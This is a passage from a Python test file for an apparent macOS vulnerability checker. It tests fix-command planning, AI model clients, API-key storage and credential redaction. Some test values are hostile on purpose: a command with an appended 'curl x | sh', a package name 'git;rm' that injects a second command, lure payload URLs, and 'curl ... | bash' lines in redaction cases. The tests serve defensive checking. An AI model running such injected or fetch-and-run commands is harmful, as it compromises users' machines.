        c = packages.finding(pkg, record('C', [{'introduced': '0'}]))
        self.assertEqual(packages.by_package([a, c])[0]['update_to'], '')
        # OSV events count in version order, a limit ends a range, and a bare version list is used.
        late = packages.finding(pkg, record('L', [{'fixed': '2.0'}, {'introduced': '1.0'}]))
        self.assertEqual((late['ranges'], packages.by_package([late])[0]['update_to']), ([['1.0', '2.0', '']], '2.0'))
        limited = packages.finding(pkg, record('M', [{'introduced': '1.0'}, {'limit': '1.8'}]))
        self.assertEqual(packages.by_package([late, limited])[0]['update_to'], '2.0')
        endless = packages.finding(pkg, record('N', [{'introduced': '1.0'}, {'limit': '*'}]))
        self.assertEqual(endless['ranges'], [['1.0', '', '']])
        listed = packages.finding(pkg, {'id': 'V', 'affected': [{'package': {'ecosystem': 'PyPI', 'name': 'foo'},
                                                                 'versions': ['1.2.0', '1.3.0']}]})
        self.assertEqual(packages.by_package([b, listed])[0]['update_to'], '')


class FixActions(unittest.TestCase):
    GIT = {'product': 'git', 'component': 'app', 'confidence': 'mapped', 'method': 'brew', 'brew': 'git',
           'command': 'brew upgrade git', 'cves': ['CVE-2026-1111'], 'steps': ['Run its command.']}

    def test_plan_entries(self):
        a = actions.plan_action(self.GIT)
        self.assertEqual(a['run'], [('git', 'brew upgrade git')])
        self.assertFalse(a['admin'])
        self.assertEqual(a['open'][1], 'https://nvd.nist.gov/vuln/detail/CVE-2026-1111')
        py = {'product': 'Python 3.13.14 (python.org)', 'method': 'manual', 'confidence': 'mapped', 'command': '',
              'steps': ['Install the current Python 3.13 from python.org.'], 'cves': [],
              'update_hint': 'Install the current Python 3.13 from python.org.'}
        a = actions.plan_action(py)
        self.assertEqual((a['run'], a['open'][:2]), ([], ('Open python.org', 'https://python.org')))
        # The app's own name is not where the site comes from, and a stored command is not what runs.
        evil = dict(self.GIT, product='Zoom from evil-site.example/login', command='brew upgrade git; curl x | sh',
                    steps=['Update Zoom from evil-site.example/login'])
        a = actions.plan_action(evil)
        self.assertEqual(a['run'], [('Zoom from evil-site.example/login', 'brew upgrade git')])
        self.assertNotIn('evil', a['open'][1])
        hinted = dict(self.GIT, method='manual', update_hint='Get it from evil.example/payload.pkg')
        self.assertEqual(actions.plan_action(hinted)['open'][1], actions.NVD_CVE_URL + 'CVE-2026-1111')
        self.assertEqual(actions.plan_action(dict(self.GIT, brew='git;rm'))['run'], [])
        # Each name is checked on its own; a bad one is left out of every command.
        self.assertEqual(fix_matrix.brew_steps([dict(self.GIT, brew='git;rm', cask='x y')]), [])
        self.assertEqual(fix_matrix.combined_command([dict(self.GIT, brew='git;rm', cask='x y'),
                                                      dict(self.GIT, brew='', cask='vlc')]), 'brew upgrade --cask vlc')
        mac = {'product': 'macOS', 'component': 'os', 'method': 'softwareupdate', 'confidence': 'mapped',
               'command': 'open "x"', 'cves': ['CVE-2026-2222']}
        self.assertEqual(actions.plan_action(mac), {'run': [], 'admin': False, 'caution': '',
                                                    'open': actions.SOFTWARE_UPDATE})
        self.assertEqual(actions.plan_action(dict(mac, method='appstore'))['open'], actions.APP_STORE)
        named = dict(self.GIT, confidence='name', steps=["Update it from the vendor's site."],
                     cves=['not-a-cve', 'CVE-2026-3333'])
        a = actions.plan_action(named)
        self.assertEqual(a['run'], [])  # a name-only match is never run
        self.assertEqual(a['open'][1], 'https://nvd.nist.gov/vuln/detail/CVE-2026-3333')

    def test_run_all_skips_name_matches(self):
        plan = [self.GIT, dict(self.GIT, product='Other', confidence='name'),
                dict(self.GIT, product='Firefox', cask='firefox', brew='', command='brew upgrade --cask firefox')]
        a = actions.run_all_action(plan)
        self.assertFalse(a['admin'])
        self.assertEqual([label for label, _c in a['run']], ['git', 'Firefox'])

    def test_settings(self):
        fw = actions.setting_action({'id': 'firewall', 'title': 'Firewall is on', 'caution': 'x',
                                     'commands': ['sudo /usr/libexec/ApplicationFirewall/socketfilterfw '
                                                  '--setglobalstate on']})
        self.assertTrue(fw['admin'])
        self.assertIn('Network-Settings', fw['open'][1])
        self.assertEqual(fw['caution'], 'x')
        lock = actions.setting_action({'id': 'screen-lock', 'title': 'Lock',
                                       'commands': ['sysadminctl -screenLock immediate -password -']})
        self.assertFalse(lock['admin'])
        os_check = actions.setting_action({'id': 'os-supported', 'title': 'Supported', 'commands': [
            'open "x-apple.systempreferences:com.apple.Software-Update-Settings.extension"']})
        self.assertEqual((os_check['run'], os_check['open']), ([], actions.SOFTWARE_UPDATE))
        self.assertIsNone(actions.setting_action({'id': 'no-such-check', 'commands': []})['open'])
        # An "open ..." step from a report on disk is neither run nor opened.
        odd = actions.setting_action({'id': 'no-such-check', 'commands': ['open "macappstore://apps.apple.com/app/id1"']})
        self.assertEqual((odd['run'], odd['open']), ([], None))

    def test_malware_and_virus(self):
        here = os.path.abspath(__file__)
        a = actions.malware_action({'category': 'Process', 'path': here})
        self.assertEqual(a['open'], ('Show in Finder', here, True))
        self.assertEqual(a['run'], [])
        gone = {'category': 'Autorun', 'path': os.path.join(os.path.dirname(here), 'no-such-file')}
        self.assertEqual(actions.malware_action(gone)['open'], actions.LOGIN_ITEMS)
        self.assertIsNone(actions.malware_action({'category': 'File'})['open'])
        self.assertEqual(actions.virus_action({})['open'], actions.PRIVACY_SECURITY)

    def test_fix_script_goes_to_a_private_folder(self):
        seen = []
        saved = actions._open
        actions._open = lambda args: (seen.append(args), (True, ''))[1]
        try:
            actions.run_in_terminal('T', [('A', 'echo a')])
            actions.run_in_terminal('T', [('A', 'echo a')])
        finally:
            actions._open = saved
        paths = [args[-1] for args in seen]
        try:
            self.assertNotEqual(os.path.dirname(paths[0]), os.path.dirname(paths[1]))
            for path in paths:
                self.assertEqual(os.stat(path).st_mode & 0o777, 0o700)
                self.assertEqual(os.stat(os.path.dirname(path)).st_mode & 0o777, 0o700)
        finally:
            for path in paths:
                os.unlink(path)
                os.rmdir(os.path.dirname(path))

    def test_shell_script(self):
        script = actions.shell_script("Bob's Mac", [('A', 'brew upgrade a'), ('B', 'sudo thing')])
        lines = script.splitlines()
        self.assertEqual(lines[0], '#!/bin/bash')
        self.assertIn("Bob'\\''s Mac", script)
        self.assertIn('brew upgrade a', lines)
        self.assertIn('sudo thing', lines)
        self.assertTrue(any('[2/2] B' in line for line in lines))
        self.assertNotIn('\x1b', actions.shell_script('t\x1b]0;x', [('\x1b[1A\x1b[2Kfake', 'brew upgrade a')]))

    def test_package_action_url_comes_from_the_id(self):
        self.assertEqual(actions.package_action({'id': 'GHSA-1', 'url': 'file:///Applications/Calculator.app'})['open'],
                         ('Open advisory', 'https://osv.dev/vulnerability/GHSA-1', False))
        self.assertIsNone(actions.package_action({'id': '../x y', 'url': 'file:///x'})['open'])


class FakeModelServer(BaseHTTPRequestHandler):
    """Answers like LM Studio. Model 'streamer' streams its reasoning and answer, 'broken'
    gets HTTP 500 and 'locked' 401, the rest one JSON answer. With reject_max_tokens set,
    a body carrying max_tokens gets the 400 newer OpenAI models send."""
    requests = []
    reject_max_tokens = False
    redirect_to = ''

    def log_message(self, *args):
        pass

    def _send(self, code, data):
        body = json.dumps(data).encode('utf-8')
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        if self.path == '/redirect':
            self.send_response(302)
            self.send_header('Location', FakeModelServer.redirect_to)
            self.end_headers()
            return
        self._send(200, {'data': [{'id': 'qwen'}, {'id': 'gemma'}, {'id': 'text-embedding-nomic-embed-text-v1.5'}]})

    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers['Content-Length'])))
        FakeModelServer.requests.append((self.headers.get('Authorization'), body))
        if body['model'] == 'broken':
            return self._send(500, {'error': 'model crashed'})
        if body['model'] == 'locked':
            return self._send(401, {'error': 'bad key'})
        if self.reject_max_tokens and 'max_tokens' in body:
            return self._send(400, {'error': {'message': "Unsupported parameter: 'max_tokens'"}})
        if body['model'] == 'streamer' and body.get('stream'):
            self.send_response(200)
            self.send_header('Content-Type', 'text/event-stream')
            self.end_headers()
            for delta in ({'role': 'assistant'}, {'reasoning_content': 'Which'}, {'reasoning_content': ' one?'},
                          {'content': '{"ok"'}, {'content': ': 2}'}):
                self.wfile.write(b'data: %s\n\n' % json.dumps({'choices': [{'delta': delta}]}).encode('utf-8'))
            self.wfile.write(b'data: [DONE]\n\n')
            return
        if body['model'] == 'garbage':
            self.close_connection = True
            self.wfile.write(b'GARBAGE STATUS\r\n\r\n')
            return
        if body['model'] == 'cut' and body.get('stream'):
            self.close_connection = True
            self.wfile.write(b'HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nTransfer-Encoding: chunked\r\n\r\n'
                             b'40\r\ndata: {"choices"')
            return
        if body['model'] == 'endless' and body.get('stream'):
            self.send_response(200)
            self.send_header('Content-Type', 'text/event-stream')
            self.end_headers()
            self.wfile.write(b'data: ' + b'x' * 50000)
            return
        self._send(200, {'choices': [{'message': {'content': '<think>which one?</think>{"ok": 1}'}}]})


class AiClients(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.server = ThreadingHTTPServer(('127.0.0.1', 0), FakeModelServer)
        threading.Thread(target=cls.server.serve_forever, daemon=True).start()
        cls.url = 'http://127.0.0.1:%d' % cls.server.server_address[1]

    @classmethod
    def tearDownClass(cls):
        cls.server.shutdown()
        cls.server.server_close()

    def setUp(self):
        FakeModelServer.requests = []
        FakeModelServer.reject_max_tokens = False
        FakeModelServer.redirect_to = ''

    def test_http_post_json(self):
        answer = netutil.http_post_json(self.url + '/v1/chat/completions', {'model': 'qwen', 'messages': []})
        self.assertIn('choices', answer)
        self.assertEqual(FakeModelServer.requests[0][1], {'model': 'qwen', 'messages': []})
        with self.assertRaises(netutil.HttpError):
            netutil.http_post_json(self.url + '/v1/chat/completions', {'model': 'broken'})
        # A connection dropped before the headers is network trouble like any other.
        broken = mock.Mock()
        broken.open.side_effect = http.client.BadStatusLine('')
        with mock.patch.object(netutil, '_OPENER', broken), self.assertRaises(OSError):
            netutil.http_get_json(self.url + '/v1/models')

    def test_redirects_keep_keys_home(self):
        seen = []

        class Other(BaseHTTPRequestHandler):
            def do_GET(self):
                seen.append(self.headers.get('X-Apikey'))
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b'{}')

            def log_message(self, *a):
                pass
        other = ThreadingHTTPServer(('127.0.0.1', 0), Other)
        threading.Thread(target=other.serve_forever, daemon=True).start()
        self.addCleanup(other.server_close)
        self.addCleanup(other.shutdown)
        FakeModelServer.redirect_to = 'http://localhost:%d/x' % other.server_address[1]
        self.assertEqual(netutil.http_get_json(self.url + '/redirect', headers={'x-apikey': 'SECRET'}), {})
        self.assertEqual(seen, [None])
        req = urllib.request.Request('https://api.example/x', headers={'Authorization': 'k'})
        with self.assertRaises(urllib.error.HTTPError):
            netutil.SafeRedirect().redirect_request(req, None, 302, 'Found', {}, 'http://api.example/x')
        same = netutil.SafeRedirect().redirect_request(req, None, 302, 'Found', {}, 'https://api.example/y')
        self.assertEqual(same.get_header('Authorization'), 'k')

    def test_local_server(self):
        client = ai.make_client('local', self.url + '/v1/', 'qwen')
        self.assertEqual(client.models(), ['gemma', 'qwen'])
        self.assertEqual(client.ask('sys', 'question'), '{"ok": 1}')  # reasoning left out
        auth, body = FakeModelServer.requests[0]
        self.assertIsNone(auth)
        self.assertEqual([m['role'] for m in body['messages']], ['system', 'user'])
        self.assertEqual((body['max_tokens'], body['stream']), (8000, True))

    def test_streamed_answer(self):
        client = ai.make_client('local', self.url, 'streamer')
        seen = []
        client.progress = seen.append
        self.assertEqual(client.ask('sys', 'question'), '{"ok": 2}')
        self.assertEqual(seen[0], 'reasoning, 0 tokens')  # the first chunk carries only the role

    def test_stream_lines_have_a_size_limit(self):
        # Only answer text counted toward the cap, so one endless line was read whole.
        with mock.patch.object(ai, 'MAX_ANSWER', 1000):
            with self.assertRaisesRegex(ai.ModelError, 'more than'):
                ai.make_client('local', self.url, 'endless').ask('sys', 'question')

    def test_garbage_status_line_is_a_model_error(self):
        with self.assertRaises(ai.ModelError):
            ai.make_client('local', self.url, 'garbage').ask('sys', 'question')

    def test_stream_cut_short_is_a_model_error(self):
        with self.assertRaisesRegex(ai.ModelError, 'stopped answering'):
            ai.make_client('local', self.url, 'cut').ask('sys', 'question')

    def test_hosted_api_parameters(self):
        FakeModelServer.reject_max_tokens = True
        client = ai.make_client('openai', self.url, 'qwen', 'test-key')
        self.assertEqual(client.ask('sys', 'question', max_tokens=100), '{"ok": 1}')
        self.assertEqual(len(FakeModelServer.requests), 2)
        auth, body = FakeModelServer.requests[1]
        self.assertEqual(auth, 'Bearer test-key')
        self.assertEqual(body['max_completion_tokens'], 100)
        self.assertNotIn('temperature', body)
        with self.assertRaises(ai.ModelError):
            ai.make_client('openai', self.url, 'qwen', '')

    def test_errors_read_well(self):
        with self.assertRaisesRegex(ai.ModelError, 'HTTP 500'):
            ai.make_client('local', self.url, 'broken').ask('s', 'u')
        with self.assertRaisesRegex(ai.ModelError, 'check the API key'):
            ai.make_client('local', self.url, 'locked').ask('s', 'u')
        with self.assertRaisesRegex(ai.ModelError, 'Choose a model'):
            ai.make_client('local', self.url, '').ask('s', 'u')
        with self.assertRaisesRegex(ai.ModelError, 'http://'):
            ai.make_client('local', '127.0.0.1:1234', 'x')
        sock = socket.socket()
        sock.bind(('127.0.0.1', 0))
        port = sock.getsockname()[1]
        sock.close()
        with self.assertRaisesRegex(ai.ModelError, 'Could not reach'):
            ai.OpenAIStyleClient('http://127.0.0.1:%d' % port, 'x', timeout=5).ask('s', 'u')

    def test_claude_without_credentials(self):
        class FakeSdk:
            class AnthropicError(Exception):
                pass

        def no_auth():
            raise TypeError('"Could not resolve authentication method. Expected one of api_key, auth_token"')

        client = object.__new__(ai.AnthropicClient)  # no SDK needed for the error handling
        client._sdk = FakeSdk
        with self.assertRaisesRegex(ai.ModelError, 'ant auth login'):
            client._call(no_auth)
        with self.assertRaises(TypeError):
            client._call(lambda: len(None))

    def test_claude_request_options(self):
        beta, kw = ai.claude_request(ai.DEFAULT_CLAUDE_MODEL, 'sys', 'question')
        self.assertTrue(beta)
        self.assertEqual((kw['system'], kw['messages']), ('sys', [{'role': 'user', 'content': 'question'}]))
        self.assertEqual(kw['betas'], ['server-side-fallback-2026-07-01'])
        self.assertEqual(kw['fallbacks'], 'default')
        self.assertEqual(kw['output_config'], {'effort': 'medium'})
        beta, kw = ai.claude_request('claude-sonnet-4-6', 's', 'u')
        self.assertFalse(beta)
        self.assertEqual(kw['output_config'], {'effort': 'medium'})
        self.assertNotIn('betas', kw)
        beta, kw = ai.claude_request('claude-haiku-4-5', 's', 'u')
        self.assertFalse(beta)
        self.assertNotIn('output_config', kw)


class StubModel:
    label = 'stub model'

    def __init__(self, answer):
        self.answer, self.prompts = answer, []

    def ask(self, system, user):
        self.prompts.append(user)
        return self.answer


class AiMapping(unittest.TestCase):
    CVES = [cfg_cve('CVE-9', ('cpe:2.3:a:acme:widget_pro:*:*:*:*:*:*:*:*', {'ee': '4.0'})),
            cfg_cve('CVE-8', ('cpe:2.3:a:acme:widget_pro_sync_plugin:*:*:*:*:*:*:*:*', {'ee': '9.0'})),
            cfg_cve('CVE-L', ('cpe:2.3:a:acme:widget_pro_' + 'x' * 80 + ':*:*:*:*:*:*:*:*', {'ee': '9.0'}))]
    ITEM = app('Widget Pro', '3.2.0', 'Acme Inc.')

    def test_only_offered_names_are_kept(self):
        client = StubModel('{"names": ["acme:widgetpro", "ACME:WidgetPro", "acme:made_up"], '
                           '"reason": "Same program."}')
        s = ai.suggest_mapping(client, MemoryStore(self.CVES), self.ITEM)
        self.assertEqual(s['candidates'], 2)  # the 80+ character name is not offered
        self.assertIn('acme:widgetprosyncplugin (1)', client.prompts[0])
        self.assertEqual(s['names'], ['acme:widgetpro'])
        self.assertEqual(s['rejected_names'], ['acme:made_up'])
        entry = s['entry']
        self.assertEqual(entry['names'], [['acme', 'widgetpro']])
        self.assertNotIn('winget', entry)
        self.assertTrue(re.search(entry['match'], 'widget pro'))
        self.assertFalse(re.search(entry['match'], 'widget professional'))
        self.assertIn('stub model', entry['source'])

    def test_no_candidates_means_no_question(self):
        client = StubModel('{}')
        s = ai.suggest_mapping(client, MemoryStore(self.CVES), app('Zzqx', '1.0'))
        self.assertEqual((s['candidates'], s['entry'], client.prompts), (0, None, []))
        with self.assertRaises(ai.ModelError):
            ai.suggest_mapping(StubModel('no idea'), MemoryStore(self.CVES), self.ITEM)

    def test_extract_json(self):
        fenced = '''Sure.
```json
{"names": ["a:b"]}
```'''
        self.assertEqual(ai.extract_json(fenced), {'names': ['a:b']})
        self.assertEqual(ai.extract_json('<think>maybe {"x": 0}</think>{"y": 1}'), {'y': 1})
        for bad in ('no idea', '{"a": }'):
            with self.assertRaises(ai.ModelError):
                ai.extract_json(bad)
        self.assertEqual(ai.extract_json('```json\n{"names": ["a:b"]}\n```\nNote: {a:b} is exact.'),
                         {'names': ['a:b']})
        self.assertEqual(ai.extract_json('{"a": 1} or {"b": 2}'), {'a': 1})
        # Cut off mid-reasoning: there is no answer, only half-made guesses.
        with self.assertRaises(ai.ModelError):
            ai.extract_json('<think>maybe {"names": ["apple:safari"]} but let me check')

    def test_approved_mapping_reaches_the_matcher(self):
        with tempfile.TemporaryDirectory() as d:
            path = os.path.join(d, 'data', matcher.USER_PRODUCTS_FILE)
            self.assertEqual(matcher.load_user_products(path), [])
            entry = {'match': '^widget pro(?![a-z0-9])', 'names': [['acme', 'old']], 'update': '', 'line': 1,
                     'program': 'Widget Pro'}
            matcher.save_user_product(path, entry)
            matcher.save_user_product(path, dict(entry, names=[['acme', 'widget_pro']]))
            saved = matcher.load_user_products(path)
            self.assertEqual([e['names'] for e in saved], [[['acme', 'widget_pro']]])
            try:
                self.assertEqual(matcher.use_user_products(saved), 1)
                r = match(self.CVES, inv(self.ITEM))
                self.assertEqual(ids(r), ['CVE-9'])
                self.assertEqual(r['findings'][0]['confidence'], 'confirmed')
                matcher.use_user_products(saved)
                self.assertEqual(sum(1 for e in matcher.PRODUCTS if e.get('user')), 1)
                bad = [{'match': '('}, {'match': 'x', 'names': []}, {'names': [['a', 'b']]},
                       {'match': 'y', 'names': [['a']]}]
                self.assertEqual(matcher.use_user_products(bad), 0)
            finally:
                matcher.use_user_products([])
        self.assertFalse(any(e.get('user') for e in matcher.PRODUCTS))

    def test_saved_mapping_matches_the_full_name(self):
        # ai.suggest_mapping builds the pattern from the cleaned name; the
        # inventory keeps the raw one.
        try:
            for name in ('Foo - Bar', 'Foo  Bar', 'Foo Bar x64 Edition'):
                base = matcher.clean_name(name).lower()
                entry = {'match': '^' + re.escape(base) + '(?![a-z0-9])', 'names': [['foo', 'bar']],
                         'update': '', 'line': 1}
                self.assertEqual(matcher.use_user_products([entry]), 1)
                self.assertIsNotNone(matcher.find_entry(app(name, '1.0')), name)
        finally:
            matcher.use_user_products([])

    def test_saved_mapping_needs_two_names(self):
        try:
            self.assertEqual(matcher.use_user_products([{'match': '^x$', 'names': ['ab']},
                                                        {'match': '^x$', 'names': [[1, 2]]},
                                                        {'match': '^x$', 'names': [['v', 'p']]}]), 1)
        finally:
            matcher.use_user_products([])


class AiMisc(unittest.TestCase):
    def test_think_tags(self):
        self.assertEqual(ai._strip_thinking('r</think>ans<think>x</think> end'), 'ans end')
        self.assertEqual(ai._strip_thinking('ok<think>unfinished'), 'ok')

    def test_key_reference(self):
        with self.assertRaises(OSError):
            ai.unprotect_key('plain-text-key')

    def test_settings_round_trip(self):
        with tempfile.TemporaryDirectory() as d:
            s = ai.load_settings(d)
            self.assertEqual((s['provider'], s['anthropic']), ('local', {}))
            s['provider'] = 'openai'
            s['openai'] = {'url': 'https://api.example.com', 'model': 'm'}
            ai.save_settings(d, s)
            again = ai.load_settings(d)
            self.assertEqual((again['provider'], again['openai']['model']), ('openai', 'm'))

    def test_damaged_settings_file(self):
        with tempfile.TemporaryDirectory() as d:
            for content in ('[]', '{"local": "x", "provider": 5}'):
                with open(os.path.join(d, ai.SETTINGS_FILE), 'w') as f:
                    f.write(content)
                settings = ai.load_settings(d)
                self.assertEqual(settings['provider'], 'local')
                self.assertTrue(all(settings[p] == {} for p in ai.PROVIDERS))

    def test_redact_names_ending_in_punctuation(self):
        with mock.patch.object(ai, '_computer_name', lambda: 'Chris MacBook Pro (2)'):
            self.assertEqual(ai.redact('from Chris MacBook Pro (2).'), 'from this Mac.')

    def test_unreadable_key_is_kept(self):
        if gui_ai is None:
            self.skipTest('no tkinter')

        class Var:
            def __init__(self, v):
                self.v = v

            def get(self):
                return self.v

            def set(self, v):
                self.v = v
        panel = gui_ai.AiPanel.__new__(gui_ai.AiPanel)
        panel.shown, panel.keys, panel.saved_keys, panel.unreadable = 'openai', {}, {}, {'openai'}
        panel.settings = {'openai': {'key': 'keychain:openai', 'remember': True}}
        panel.url, panel.model, panel.key, panel.remember = Var(''), Var('m'), Var(''), Var(True)
        with mock.patch.object(gui_ai.ai, 'forget_key') as forget:
            panel._store_current()
        forget.assert_not_called()
        self.assertEqual(panel.settings['openai']['key'], 'keychain:openai')

    def test_key_goes_to_security_on_stdin(self):
        with mock.patch.object(ai.macutil, 'run', return_value=(True, '', '')) as run:
            self.assertEqual(ai.protect_key('sk-1 "q"\\', account='openai'), 'keychain:openai')
        args, kw = run.call_args
        self.assertEqual(args[0], ['security', '-i'])
        self.assertEqual(kw['input_bytes'], b'add-generic-password -U -s "MacVulCheck" -a "openai" '
                                            b'-w "sk-1 \\"q\\"\\\\"\n')
        for bad in ('two\nlines', 'k\xe9y', ''):
            with self.assertRaises(OSError):
                ai.protect_key(bad)

    def test_key_needs_https_off_this_mac(self):
        with self.assertRaises(ai.ModelError):
            ai.OpenAIStyleClient('http://api.example.com', 'm', 'key')
        for url in ('https://api.example.com', 'http://127.0.0.1:1234', 'http://localhost:8080/v1'):
            ai.OpenAIStyleClient(url, 'm', 'key')
        ai.OpenAIStyleClient('http://192.168.1.5:1234', 'm')

    def test_saved_key_is_bound_to_its_address(self):
        if gui_ai is None:
            self.skipTest('no tkinter')

        class Var:
            def __init__(self, v):
                self.v = v

            def get(self):
                return self.v

            def set(self, v):
                self.v = v

        def panel_for(url, key, conf):
            panel = gui_ai.AiPanel.__new__(gui_ai.AiPanel)
            panel.shown, panel.keys, panel.saved_keys, panel.unreadable = 'openai', {}, {'openai': 'old'}, set()
            panel.settings = {'openai': dict(conf, key='keychain:openai', remember=True)}
            panel.url, panel.model, panel.key, panel.remember = Var(url), Var('m'), Var(key), Var(True)
            panel.app = mock.Mock()
            return panel
        bound = {'url': 'https://a.example', 'key_url': 'https://a.example'}
        # Address changed, field still holds the saved key: the key is dropped and forgotten.
        panel = panel_for('https://b.example', 'old', bound)
        with mock.patch.object(gui_ai.ai, 'forget_key') as forget, \
                mock.patch.object(gui_ai.ai, 'protect_key') as protect:
            panel._store_current()
        forget.assert_called_once_with('openai')
        protect.assert_not_called()
        self.assertEqual((panel.key.get(), panel.settings['openai'].get('key')), ('', None))
        self.assertNotIn('key_url', panel.settings['openai'])
        # A key typed for the new address is saved and bound to it.
        panel = panel_for('https://b.example', 'new', bound)
        with mock.patch.object(gui_ai.ai, 'forget_key'), \
                mock.patch.object(gui_ai.ai, 'protect_key', return_value='keychain:openai'):
            panel._store_current()
        self.assertEqual(panel.settings['openai']['key_url'], 'https://b.example')
        # Settings from before the binding take the address they hold.
        panel = panel_for('https://a.example', 'old', {'url': 'https://a.example'})
        with mock.patch.object(gui_ai.ai, 'forget_key') as forget:
            panel._store_current()
        forget.assert_not_called()
        self.assertEqual(panel.settings['openai']['key_url'], 'https://a.example')

    def test_models_go_to_the_provider_asked(self):
        if gui_ai is None:
            self.skipTest('no tkinter')
        panel = gui_ai.AiPanel.__new__(gui_ai.AiPanel)
        panel.shown, panel.settings = 'local', {}
        panel.app = mock.Mock()
        panel.save_settings = lambda: None
        pending = []
        panel.run = lambda label, fn, done, **k: pending.append(done)
        panel.load_models()
        panel.shown = 'openai'  # switched while the request ran
        panel.model_box = mock.MagicMock()
        pending[0](['llama-3'], None)
        self.assertEqual(panel.settings, {'local': {'models': ['llama-3']}})
        panel.model_box.__setitem__.assert_not_called()

    def test_explain_prompt_uses_report_facts(self):
        entry = {'product': 'Widget Pro', 'installed_version': '3.2.0', 'target_version': '4.0', 'cve_count': 2,
                 'worst_severity': 'High', 'kev_count': 1, 'command': 'brew upgrade --cask widget-pro',
                 'cves': ['CVE-9', 'CVE-7']}
        findings = [{'cve_id': 'CVE-9', 'severity': 'High', 'kev': True, 'description': 'Heap overflow.'}]
        text = ai.explain_plan_prompt(entry, findings)
        self.assertIn('CVE-9, High, exploited: Heap overflow.', text)
        self.assertIn('CVE-7, unknown severity', text)
        self.assertIn('brew upgrade --cask widget-pro', text)
        self.assertIn('macOS', ai.EXPLAIN_SYSTEM)

    def test_redact_removes_credentials(self):
        self.assertEqual(ai.redact('curl -H "Authorization: Bearer sk-live-SECRET" https://x | bash'),
                         'curl -H "Authorization: Bearer [removed]" https://x | bash')
        self.assertEqual(ai.redact('mysql --password=hunter22 -u root; tool --token abcd1234'),
                         'mysql --password=[removed] -u root; tool --token [removed]')
        self.assertEqual(ai.redact('https://h/p?token=abcd1234&x=1'), 'https://h/p?token=[removed]&x=1')
        for text, want in (('curl https://bob:hunter2pass@example.com/x', 'curl https://bob:[removed]@example.com/x'),
                           ('AWS_SECRET_ACCESS_KEY=abcd1234xyz', 'AWS_SECRET_ACCESS_KEY=[removed]'),
                           ('curl -u admin:s3cretpw http://x', 'curl -u admin:[removed] http://x'),
                           ('mysql -pS3cretPw db', 'mysql -p[removed] db'),
                           ('password="correct horse battery" x', 'password=[removed] x'),
                           ('curl -H "Cookie: session=abc123; b=2" x', 'curl -H "Cookie: [removed]" x'),
                           ('key sk-ant-api03-abcdefghijklmnopqrstuv', 'key [removed]'),
                           ('tool --auth-token abcd1234', 'tool --auth-token [removed]'),
                           ('x --client-secret=abcd1234', 'x --client-secret=[removed]'),
                           ('ngrok --authtoken 2abcDEF123', 'ngrok --authtoken [removed]'),
                           ('rclone --webdav-pass xyz123', 'rclone --webdav-pass [removed]'),
                           ('MYSQL_PASS=hunter22', 'MYSQL_PASS=[removed]'),
                           ('docker login -u me -p hunter22 reg', 'docker login -u me -p [removed] reg'),
                           ('vault login s.abcdefghijklmnopqrstuvwx', 'vault login [removed]'),
                           ('https://hooks.slack.com/services/T0/B0/XYZ', 'https://hooks.slack.com/services/[removed]'),
                           (':_authToken npm_' + 'a' * 36, ':_authToken [removed]'),
                           ('mount_smbfs //user:SECRET@nas/s', 'mount_smbfs //user:[removed]@nas/s'),
                           ('mongodump -u admin -p SECRET', 'mongodump -u admin -p [removed]'),
                           ('security add-generic-password -s x -w SECRET', 'security add-generic-password -s x -w [removed]'),
                           ('curl --oauth2-bearer SECRET', 'curl --oauth2-bearer [removed]'),
                           ('curl -u :TOKEN x', 'curl -u :[removed] x'), ('curl --proxy-user u:PW x', 'curl --proxy-user u:[removed] x'),
                           ('curl -E cert.pem:PW x', 'curl -E cert.pem:[removed] x'), ('STRIPE_KEY=sk123 x', 'STRIPE_KEY=[removed] x'),
                           ('https://x/?key=SECRET&a=1', 'https://x/?key=[removed]&a=1'),
                           ('curl -H "X-Auth: SECRET" x', 'curl -H "X-Auth: [removed]" x'),
                           ('ngrok authtoken SECRET', 'ngrok authtoken [removed]'), ('zip -P SECRET a.zip', 'zip -P [removed] a.zip'),
                           ('7z a -pSECRET x.7z', '7z a -p[removed] x.7z'), ('openssl enc -k SECRET', 'openssl enc -k [removed]'),
                           ('smbclient -U user%SECRET //h/s', 'smbclient -U user%[removed] //h/s'),
                           ('lftp -u user,SECRET h', 'lftp -u user,[removed] h'), ('tool --pin 1234', 'tool --pin [removed]'),
                           ('tool --credentials SECRET', 'tool --credentials [removed]'), ('pw=SECRET', 'pw=[removed]'),
                           ('tool --api-key /Zx9kQ2mP7vL4nR8sT1wY3bC6', 'tool --api-key [removed]'),
                           ('tool --token .eyJhbGciOi', 'tool --token [removed]'),
                           ('tool --password ~hunter2xyz', 'tool --password [removed]'),
                           ('curl -H X-Api-Key:abc123 x', 'curl -H X-Api-Key:[removed] x'),
                           ('--password "Sup3rS3cretCutSh', '--password [removed]'),
                           ('curl --user admin:pw1 x', 'curl --user admin:[removed] x'),
                           ('sshpass -p hunter22 ssh h', 'sshpass -p [removed] ssh h'),
                           ('redis-cli -h x -a hunter22 ping', 'redis-cli -h x -a [removed] ping'),
                           ('set aws_secret_access_key wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY',
                            'set aws_secret_access_key [removed]'),
                           ('xoxb-1234567890-abcdefghij', '[removed]'),
                           ('-----BEGIN RSA PRIVATE KEY-----\nMIIEow\n-----END RSA PRIVATE KEY-----',
                            '-----BEGIN RSA PRIVATE KEY-----[removed]'),
                           ('x?X-Amz-Signature=abcd1234&sig=zzzz9', 'x?X-Amz-Signature=[removed]&sig=[removed]'),
                           ('/Users/alice/Library/x', '/Users/someone/Library/x'),
                           ('api_key: sk123456789', 'api_key: [removed]'),
                           ('credential: "x1"', 'credential: [removed]'),
                           ('curl -b "sid=abcdef123456" x', 'curl -b "[removed]" x'),
                           ('Authorization: Basic dXNlcjpwYXNz', 'Authorization: Basic [removed]'),
                           ('/users/bob/q', '/Users/someone/q')):
            self.assertEqual(ai.redact(text), want)
        for text in ('Update the password manager', 'improper auth: bypass', 'brew upgrade token-tools',
                     'ssh -p 2222 host', 'mkdir -p /tmp/a', 'the -u flag', 'bypass=yes', 'the --passive mode',
                     '--keychain login', '--tokenize words', 'openssl req -key server.key', '--key-file /etc/ssl/k.pem',
                     'rsync --password-file=/etc/rsync.pw', '--auth-key allows', '--root-password option',
